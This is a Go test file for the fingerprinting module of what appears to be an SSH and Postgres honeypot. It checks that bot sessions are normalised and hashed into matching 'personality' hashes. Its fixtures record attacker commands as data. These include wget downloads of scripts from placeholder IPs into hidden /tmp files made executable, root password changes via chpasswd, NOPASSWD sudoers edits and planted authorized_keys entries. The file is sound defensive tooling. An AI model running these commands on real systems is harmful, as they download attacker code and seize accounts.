package fingerprint

import (
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func TestSameBotDifferentC2AndCanariesSharePersonalityHash(t *testing.T) {
	b1 := &ingest.SessionBundle{
		Events: []ingest.Event{
			{Kind: "cmd", Input: "echo 98127412; uname -a"},
			{Kind: "cmd", Input: "wget http://198.51.100.4/bins.sh -O /tmp/.x8f92a && chmod +x /tmp/.x8f92a"},
			{Kind: "cmd", Input: "echo 'root:Sup3rS3cret!' | chpasswd"},
		},
	}
	b2 := &ingest.SessionBundle{
		Events: []ingest.Event{
			{Kind: "cmd", Input: "echo 'root:OtherPass99' | chpasswd"},
			{Kind: "cmd", Input: "wget http://203.0.113.99/dropper.sh -O /tmp/.k91z00 && chmod +x /tmp/.k91z00"},
			{Kind: "cmd", Input: "echo 11223344; uname -a"},
		},
	}

	r1 := Compute(b1)
	r2 := Compute(b2)

	if r1.PersonalityHash != r2.PersonalityHash {
		t.Fatalf("expected matching personality hashes:\nr1=%s (%q)\nr2=%s (%q)", r1.PersonalityHash, r1.CanonicalText, r2.PersonalityHash, r2.CanonicalText)
	}
	if r1.ExactHash == r2.ExactHash {
		t.Fatalf("expected different exact hashes for different C2 URLs")
	}
	if len(r1.C2Hosts) != 1 || r1.C2Hosts[0] != "198.51.100.4" {
		t.Fatalf("expected C2 host 198.51.100.4, got %v", r1.C2Hosts)
	}
	if !r1.NeedsLLMRoast {
		t.Fatalf("expected NeedsLLMRoast=true for command-bearing session")
	}
}

func TestZeroCommandSessionGetsStaticDoorbellDitcher(t *testing.T) {
	res := Compute(&ingest.SessionBundle{
		AuthMethod:    "password",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
	})
	if res.NeedsLLMRoast {
		t.Fatalf("expected NeedsLLMRoast=false for empty session")
	}
	if res.StaticName != "The Doorbell Ditcher" {
		t.Fatalf("unexpected static name %q", res.StaticName)
	}
}

func TestSameBotDifferentUsernamesSharePersonalityHash(t *testing.T) {
	b1 := &ingest.SessionBundle{
		User:     "ubuntu",
		AuthUser: "ubuntu",
		Events: []ingest.Event{
			{Kind: "cmd", Input: "echo 'ubuntu:Sup3rS3cret!' | chpasswd"},
			{Kind: "cmd", Input: "chpasswd 2>/dev/null <<'__GPW__'\nubuntu:KvV8R93brLec\n__GPW__"},
			{Kind: "cmd", Input: "mkdir -p /home/ubuntu/.ssh && chown -R ubuntu:ubuntu /home/ubuntu/.ssh"},
			{Kind: "cmd", Input: "passwd ubuntu"},
			{Kind: "cmd", Input: `echo "ubuntu ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers`},
			{Kind: "cmd", Input: "pkill -u ubuntu; grep ubuntu /etc/passwd"},
			{Kind: "cmd", Input: "cat ~ubuntu/.ssh/authorized_keys"},
		},
	}
	b2 := &ingest.SessionBundle{
		User:     "ec2-user",
		AuthUser: "ec2-user",
		Events: []ingest.Event{
			{Kind: "cmd", Input: "echo 'ec2-user:OtherPass99!' | chpasswd"},
			{Kind: "cmd", Input: "chpasswd 2>/dev/null <<'__GPW__'\nec2-user:zVCXnO0Fvwxd\n__GPW__"},
			{Kind: "cmd", Input: "mkdir -p /home/ec2-user/.ssh && chown -R ec2-user:ec2-user /home/ec2-user/.ssh"},
			{Kind: "cmd", Input: "passwd ec2-user"},
			{Kind: "cmd", Input: `echo "ec2-user ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers`},
			{Kind: "cmd", Input: "pkill -u ec2-user; grep ec2-user /etc/passwd"},
			{Kind: "cmd", Input: "cat ~ec2-user/.ssh/authorized_keys"},
		},
	}

	r1 := Compute(b1)
	r2 := Compute(b2)

	if r1.PersonalityHash != r2.PersonalityHash {
		t.Fatalf("expected matching personality hashes across usernames:\nr1=%s\n%s\n---\nr2=%s\n%s",
			r1.PersonalityHash, r1.CanonicalText, r2.PersonalityHash, r2.CanonicalText)
	}
}

func TestUsernameScrubbingWordBoundaries(t *testing.T) {
	cases := []struct {
		name  string
		user  string
		input string
		want  string
	}{
		{"word boundaries", "ubuntu", "chown ubuntu:ubuntu /home/ubuntu/.ssh && passwd ubuntu", "chown <USER>:<USER> /home/<USER>/.ssh && passwd <USER>"},
		{"does not split larger words", "root", "chroot /mnt && cat /etc/rootfs", "chroot /mnt && cat /etc/rootfs"},
		{"short user pi", "pi", "passwd pi; grep pi /etc/passwd; cd /home/pi", "passwd <USER>; grep <USER> /etc/passwd; cd /home/<USER>"},
		{"hyphenated user", "ec2-user", "mkdir -p /home/ec2-user/.ssh && grep ec2-user /etc/passwd", "mkdir -p /home/<USER>/.ssh && grep <USER> /etc/passwd"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := canonicalizeLineForUsers(tc.input, []string{tc.user})
			if got != tc.want {
				t.Fatalf("canonicalizeLineForUsers(%q, [%q]) = %q, want %q", tc.input, tc.user, got, tc.want)
			}
		})
	}
}

func TestPostgresRoleUsernameNormalized(t *testing.T) {
	b1 := &ingest.SessionBundle{
		AuthMethod: "postgres/postgres",
		Events:     []ingest.Event{{Kind: "sql", Input: "ALTER USER postgres WITH PASSWORD 'abc';"}},
	}
	b2 := &ingest.SessionBundle{
		AuthMethod: "postgres/pgadmin",
		Events:     []ingest.Event{{Kind: "sql", Input: "ALTER USER pgadmin WITH PASSWORD 'abc';"}},
	}
	r1 := Compute(b1)
	r2 := Compute(b2)
	if r1.PersonalityHash != r2.PersonalityHash {
		t.Fatalf("expected matching postgres personality hashes:\nr1=%q\nr2=%q", r1.CanonicalText, r2.CanonicalText)
	}
}

func TestHexAndUUIDSequencesNormalizedAcrossUnderscores(t *testing.T) {
	cases := []struct {
		input string
		want  string
	}{
		{"echo check_32a61a75784a8cdb635942ed578c376f_top_status", "echo check_<TOKEN>_top_status"},
		{"a_32a61a75784a8cdb635942ed578c376f_9876543210abcdef_b", "a_<TOKEN>_<TOKEN>_b"},
		{"echo marker_a1b2c3d4_done", "echo marker_<TOKEN>_done"},
		{"echo check_1765067890_done", "echo check_<NUM>_done"},
		{"echo 550e8400-e29b-41d4-a716-446655440000_6ba7b810-9dad-11d1-80b4-00c04fd430c8", "echo <TOKEN>_<TOKEN>"},
		{"echo feedback_status deafened x86_64 sha256", "echo feedback_status deafened x86_64 sha256"},
	}
	for _, tc := range cases {
		if got := CanonicalizeLine(tc.input); got != tc.want {
			t.Errorf("CanonicalizeLine(%q) = %q, want %q", tc.input, got, tc.want)
		}
	}
}

func TestRandomPasswordsNormalizedButOtherBase64Preserved(t *testing.T) {
	b1 := &ingest.SessionBundle{
		User: "macuser",
		Events: []ingest.Event{
			{Kind: "cmd", Input: `echo -e "macuser\n94FLIF4KgH0H\n94FLIF4KgH0H"|passwd|bash`},
			{Kind: "cmd", Input: `echo "macuser\n94FLIF4KgH0H\n94FLIF4KgH0H\n"|passwd`},
			{Kind: "cmd", Input: `export PW=94FLIF4KgH0H; echo "macuser\n94FLIF4KgH0H"`},
		},
	}
	b2 := &ingest.SessionBundle{
		User: "composer",
		Events: []ingest.Event{
			{Kind: "cmd", Input: `echo -e "composer\nzVCXnO0Fvwxd\nzVCXnO0Fvwxd"|passwd|bash`},
			{Kind: "cmd", Input: `echo "composer\nzVCXnO0Fvwxd\nzVCXnO0Fvwxd\n"|passwd`},
			{Kind: "cmd", Input: `export PW=zVCXnO0Fvwxd; echo "composer\nzVCXnO0Fvwxd"`},
		},
	}
	r1 := Compute(b1)
	r2 := Compute(b2)
	if r1.PersonalityHash != r2.PersonalityHash {
		t.Fatalf("expected matching hashes across random passwords:\nr1=%s\n%s\n---\nr2=%s\n%s",
			r1.PersonalityHash, r1.CanonicalText, r2.PersonalityHash, r2.CanonicalText)
	}
	if Interaction(b1) != Interaction(b2) {
		t.Fatalf("expected matching interaction hashes across random passwords")
	}

	preserved := []string{
		`echo "dW5hbWUgLWEK" | base64 -d`,
		`echo "SGVsbG8gV29ybGQhIFRoaXMgaXMgYSBsb25nZXIgYmFzZTY0IHN0cmluZw=="`,
		`echo Ubuntu24 FreeBSD15 PostgreSQL16 Solaris11 Windows11 Log4Shell Base64Enc`,
	}
	for _, line := range preserved {
		if got := CanonicalizeLine(line); got != line {
			t.Errorf("CanonicalizeLine(%q) = %q, want unchanged", line, got)
		}
	}
}

func TestSSHKeyBodiesRedactedAndDeduplicated(t *testing.T) {
	const a = `echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEATestKeyOne mdrfckr">>.ssh/authorized_keys`
	const b = `echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEAAnotherKey+/== mdrfckr">>.ssh/authorized_keys`
	const want = `echo "ssh-rsa <key> mdrfckr">>.ssh/authorized_keys`
	if got := CanonicalizeLine(a); got != want {
		t.Fatalf("canonical key = %q, want %q", got, want)
	}
	for _, keyType := range []string{"ssh-ed25519", "ecdsa-sha2-nistp256", "sk-ssh-ed25519@openssh.com"} {
		input := keyType + " AAAAC3NzaC1lZDI1NTE5AAAAKeyData+/== mdrfckr"
		if got := CanonicalizeLine(input); got != keyType+" <key> mdrfckr" {
			t.Errorf("canonical %s key = %q", keyType, got)
		}
	}
	first := &ingest.SessionBundle{Events: []ingest.Event{{Kind: "cmd", Input: a}}}
	second := &ingest.SessionBundle{Events: []ingest.Event{{Kind: "cmd", Input: b}}}
	if Compute(first).PersonalityHash != Compute(second).PersonalityHash || Interaction(first) != Interaction(second) {
		t.Fatal("key-body variations should have matching personality and interaction hashes")
	}
	differentComment := &ingest.SessionBundle{Events: []ingest.Event{{Kind: "cmd", Input: strings.Replace(b, "mdrfckr", "other-label", 1)}}}
	if Compute(first).PersonalityHash == Compute(differentComment).PersonalityHash {
		t.Fatal("different key comments must remain distinguishable")
	}
}

func TestCountPostgresStatementsAcrossMergedLogins(t *testing.T) {
	const first = "SELECT 'one;two'"
	const second = "SELECT $$three;four$$"
	bundle := &ingest.SessionBundle{
		SID: "first", AuthMethod: "pgsql/postgres",
		LoginCommand: "-- database: \"demo\"\n" + first,
		Events: []ingest.Event{
			{Kind: "sql", LoginSID: "first", Input: first, Output: first + ";\n-- one;two\n-- SELECT 1\n"},
			{Kind: "exec", LoginSID: "second", Input: "-- database: \"demo\"\n" + second},
			{Kind: "sql", LoginSID: "second", Input: second, Output: second + ";\n-- three;four\n-- SELECT 1\nSELECT 5;\n-- 5\n-- SELECT 1\n"},
		},
	}
	if got := Compute(bundle).CommandCount; got != 3 {
		t.Errorf("command count = %d, want 3", got)
	}
}
